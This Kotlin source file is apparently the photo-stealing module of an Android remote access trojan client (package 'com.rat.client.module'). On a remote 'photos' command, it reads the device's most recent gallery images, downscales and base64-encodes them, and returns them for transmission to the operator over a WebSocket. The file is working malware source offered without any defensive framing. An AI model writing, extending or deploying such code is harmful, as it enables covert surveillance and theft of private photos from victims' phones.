package com.rat.client.module

import android.content.ContentUris
import android.content.Context
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.provider.MediaStore
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream

class PhotosModule(private val ctx: Context) : Module {
    override fun commands() = listOf("photos")

    override suspend fun handle(cmd: String, args: JSONObject): JSONObject {
        val limit = args.optInt("limit", 30)
        val out = JSONArray()
        try {
            val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            val projection = arrayOf(
                MediaStore.Images.Media._ID,
                MediaStore.Images.Media.DISPLAY_NAME,
                MediaStore.Images.Media.SIZE,
                MediaStore.Images.Media.DATE_ADDED,
            )
            ctx.contentResolver.query(uri, projection, null, null,
                "${MediaStore.Images.Media.DATE_ADDED} DESC LIMIT $limit")?.use { c ->
                val idIdx = c.getColumnIndex(MediaStore.Images.Media._ID)
                val nameIdx = c.getColumnIndex(MediaStore.Images.Media.DISPLAY_NAME)
                val sizeIdx = c.getColumnIndex(MediaStore.Images.Media.SIZE)
                while (c.moveToNext()) {
                    try {
                        val id = c.getLong(idIdx)
                        val itemUri = ContentUris.withAppendedId(uri, id)
                        val bmp = loadScaledBitmap(itemUri)
                        if (bmp != null) {
                            val b64 = bitmapToBase64(bmp)
                            bmp.recycle()
                            out.put(JSONObject()
                                .put("name", c.getString(nameIdx))
                                .put("size", c.getLong(sizeIdx))
                                .put("data", b64))
                        }
                    } catch (_: Exception) {}
                }
            }
            return JSONObject().put("ok", true).put("count", out.length()).put("data", out)
        } catch (e: Exception) {
            return JSONObject().put("ok", false).put("error", e.message ?: "photos error")
        }
    }

    /** 缩放到最长边 720，避免大图 base64 撑爆 WebSocket */
    private fun loadScaledBitmap(uri: android.net.Uri): Bitmap? {
        return try {
            val opt = BitmapFactory.Options().apply { inJustDecodeBounds = true }
            ctx.contentResolver.openInputStream(uri)?.use { BitmapFactory.decodeStream(it, null, opt) }
            if (opt.outWidth <= 0) return null

            var sample = 1
            val maxEdge = maxOf(opt.outWidth, opt.outHeight)
            while (maxEdge / sample > 1440) sample *= 2

            val dec = BitmapFactory.Options().apply { inSampleSize = sample }
            ctx.contentResolver.openInputStream(uri)?.use {
                BitmapFactory.decodeStream(it, null, dec)
            }
        } catch (_: Exception) { null }
    }

    private fun bitmapToBase64(bmp: Bitmap): String {
        val bos = ByteArrayOutputStream()
        bmp.compress(Bitmap.CompressFormat.JPEG, 55, bos)
        return Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP)
    }
}
